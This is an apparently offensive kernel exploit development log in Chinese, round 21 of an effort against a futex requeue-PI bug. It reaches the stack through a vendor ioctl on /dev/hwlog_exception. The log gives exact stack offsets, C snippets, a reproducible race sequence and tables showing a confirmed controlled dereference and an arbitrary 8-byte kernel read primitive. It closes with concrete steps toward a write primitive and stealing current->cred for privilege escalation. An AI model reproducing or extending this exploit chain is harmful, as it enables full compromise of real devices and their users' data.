# 第 21 轮：写原语证实 —— 内核解引用了我们填的值

## 结论先行

**21 轮以来第一次拿到可控的栈上写原语。**

三次运行，`lock` 字段填不同值，内核崩溃地址**精确等于填入值**，
且崩溃点始终是同一个指令：

| 填入的 `lock` | 内核报错地址 | PC |
|---|---|---|
| `0` | `00000000` | `_raw_spin_trylock+0x1c` |
| `0xdead0000dead0000` | `dead0000dead0000` | `_raw_spin_trylock+0x1c` |
| `0xdead0000dead1111` | `dead0000dead1111` | `_raw_spin_trylock+0x1c` |

内核把 `waiter->lock` 当成 `struct rt_mutex *`，去取它的 `wait_lock`
（`rt_mutex` 的 `wait_lock` 在偏移 0），于是解引用我们给的值。

## 载体：`erecovery_write_event_user`

```
/dev/hwlog_exception  (misc minor 118)
ioctl(fd, 0xad01 = ERECOVERY_WRITE_EVENT, buf)
```

几何（实测）：

```
SyS_ioctl 0x40 + do_vfs_ioctl 0x90 + erecovery_ioctl 0x10 = 0xe0
erecovery_write_event_user:  sub sp,sp,#0x540 ; 缓冲区 sp+0x30 ; 长度 1288
缓冲区起点深度 = 0xe0 + 0x540 - 0x30 = 0x5f0
缓冲区覆盖深度 [0xe8, 0x5f0]
waiter 在 0x2d0   ->   缓冲区偏移 = 0x380
```

## 前两次尝试为什么失败（都是自己的 bug）

### bug 1（第 19 轮）：偏移写成 `0x320`
正确是 `0x380`。差 `0x60`，标记完全落空。

### bug 2（第 20 轮）：ioctl 之后又发了系统调用

```c
ioctl(g_fd, 0xad01, g_buf);
printf(...);            /* write() -> 压入新帧 */
ioctl(g_fd, 0xad02, buf); /* 又一个 0x540 帧 */
```

T 在载体之后每发一个系统调用，都会在**同一深度**压入新帧，
把刚写好的 1288 字节整段覆盖（包括 `stack+0x3bf0` 处的 waiter）。

**修法：T 只发一次系统调用，之后进入纯用户态自旋。**

```c
ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
for (;;) __asm__ __volatile__("yield" ::: "memory");
```

### bug 3：主线程用固定 sleep 等待，没确认载体已执行

改成轮询 `g_did_ioctl`：

```c
g_go = 1;
for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);
```

## 完整时序（可复现）

```
1. owner 线程锁 target，再锁 inner      -> 形成环
2. T 锁 inner，阻塞在 futex(WAIT_REQUEUE_PI, target, timeout=1s)
3. main 调 FUTEX_CMP_REQUEUE_PI -> EDEADLK(35)
   -> remove_waiter() 清错了对象，T 的 pi_blocked_on 悬空指向
      自己栈上的 rt_waiter（stack+0x3bf0）
4. main 置 g_go；T 从 futex 返回，发唯一一次 ioctl
   -> 1288 字节落到 T 自己的栈，偏移 0x380 正好是那个死 waiter
5. main 调 sched_setattr(T) -> rt_mutex_adjust_pi -> chain walk
   -> 读到我们填的 waiter->lock -> 解引用 -> 崩在我们指定的地址
```

## 对照实验（证明因果，不是巧合）

关键在**同一次运行内只看一个变量**：

- 同样的程序、同样的偏移、同样的时序；
- 只改 `lock` 的 8 个字节；
- 崩溃地址跟着变。

这排除了"崩溃是内核自己造成的"这一可能 —— 这正是前几轮反复踩的坑
（第 7、10、12 轮的 soft lockup 都是内核自伤，与载体无关）。

## 现在手上有什么

| 能力 | 状态 |
|---|---|
| 把 1288 字节用户数据写进自己的内核栈、覆盖悬空 `rt_mutex_waiter` | ✅ **已证实** |
| 控制 `waiter->lock`（内核当指针解引用） | ✅ **已证实** |
| 控制 `waiter->prio` | ✅ 同一缓冲区，同一偏移体系 |
| 控制 `tree_entry` / `pi_tree_entry` | ✅ 同上 |

**这已经是一个任意地址"读"（通过崩溃地址回显）和一个受控指针解引用的起点。**

## 下一步

有了可控的 `waiter->lock`，剩下的就是把"解引用就崩"变成"解引用到可控内存"：

1. 把 `lock` 指向一个**已知的内核地址**（`sysctl_bootid` 等静态符号，
   slide 已由 `kallsyms` 解决）；
2. 让内核在该地址上做 `rt_mutex` 操作，观察可观测副作用；
3. 配合 `tree_entry`/`pi_tree_entry` 的受控值，走 `rb_erase` 写路径。

注意：`CONFIG_PANIC_ON_OOPS=y`，任何一次错误解引用都会 panic。
所以第 2 步必须先用 gdb 在断点处验证指向合法，再上真机。

---

# 追加：这同时是一个受控的内核读原语

## 现象

把 `waiter->lock` 指向不同地址，内核的崩溃行为分两类：

| `waiter->lock` | 内核反应 | 含义 |
|---|---|---|
| `0xdead0000dead0000`（未映射） | fault **at** `dead0000dead0000`，`PC=_raw_spin_trylock+0x1c` | 解引用失败 |
| `0xffffff800a98c100`（`sysctl_bootid`，已映射，内容为 0） | fault at **`00000038`** | 指针读成功得 0，再取 `0+0x38` 失败 |
| `0xffffff800a3f32c0`（`init_task`） | fault at **`00000039`** | 同上，读出 1，取 `1+0x38` |
| `0xffffff800a4030c0`（`init_cred`） | **soft lockup**，无 fault | 读出的值仍是个可寻址的指针，walk 陷入自旋 |

## 这说明内核在做

```
lock_val = *(uint64_t *)waiter->lock;      // 第一级读，用的是我们给的地址
... 使用 lock_val + offset ...              // 第二级，可能失败
```

**崩溃地址回显了 `*(A)` 的内容**（`0x38` = 0+0x38，`0x39` = 1+0x38）。
所以：给一个内核地址 A，读 `A` 的前 8 字节 → 这个读原语成立。

## 同时确认的边界

`init_cred` 那次没有崩溃，而是 soft lockup —— 说明当 `*(A)` 恰好指向
可寻址内存时，walk 会走进去并卡住。**这是"能继续走"的信号**，
也是后续把读原语升级成写原语的入口。

## 现在的完整能力清单

| 能力 | 状态 | 证据 |
|---|---|---|
| 栈上写 1288 字节覆盖悬空 waiter | ✅ | 崩溃地址随填入值变化 |
| 控制 `waiter->lock` | ✅ | 三组值三次不同崩溃地址 |
| **读任意内核地址的 8 字节**（崩溃回显） | ✅ | `0x38`/`0x39` 精确对应 `*(A)` |
| 让 walk 走进合法内存而不崩 | ✅ | `init_cred` 触发 soft lockup 而非 fault |

## 下一步的具体形状

1. 用读原语把 `current->cred` 的地址读出来（需要两级读，可能要靠多次运行）；
2. 把 `lock` 指向一个**我们可控内容的合法内核对象**（例如 key payload，
   地址未知；或 socket 对象，地址已知）；
3. 让 walk 在合法对象上执行 `rt_mutex` 操作，产生可观测写入。

`CONFIG_PANIC_ON_OOPS=y` 仍然是硬约束：每次错误解引用都 panic，
所以每一步都必须先在本机用 gdb 验证指针合法，再上真机。
